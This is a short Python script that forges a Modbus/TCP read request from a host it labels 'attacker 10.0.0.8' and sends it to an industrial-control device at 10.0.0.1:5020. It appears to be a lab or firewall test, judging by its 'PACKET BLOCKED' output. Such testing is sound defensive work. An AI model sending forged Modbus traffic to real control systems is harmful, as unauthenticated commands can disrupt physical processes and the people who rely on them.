import socket
import struct

CIU_IP = '10.0.0.1'
CIU_PORT = 5020

def send_modbus():
    transaction_id = 999
    unit_id = 5
    function_code = 0x03
    register = 0x0001
    value = 0x0000

    pdu = struct.pack(
        '>BHH',
        function_code,
        register,
        value
    )

    mbap = struct.pack(
        '>HHHB',
        transaction_id,
        0,
        1 + len(pdu),
        unit_id
    )

    packet = mbap + pdu

    try:
        s = socket.socket(
            socket.AF_INET,
            socket.SOCK_STREAM
        )

        s.setsockopt(
            socket.IPPROTO_TCP,
            socket.TCP_NODELAY,
            1
        )

        s.settimeout(3)

        print(
            f'Sending forged Modbus packet '
            f'from attacker 10.0.0.8 '
            f'to CIU {CIU_IP}:{CIU_PORT}'
        )

        s.connect((CIU_IP, CIU_PORT))
        print('TCP connection established')

        s.sendall(packet)
        print('Modbus payload sent')

        try:
            response = s.recv(256)
            print(f'Received response: {response.hex()}')
        except socket.timeout:
            print('No response received')

        s.close()

    except Exception as e:
        print(f'CONNECTION / PACKET BLOCKED: {e}')

if __name__ == '__main__':
    send_modbus()
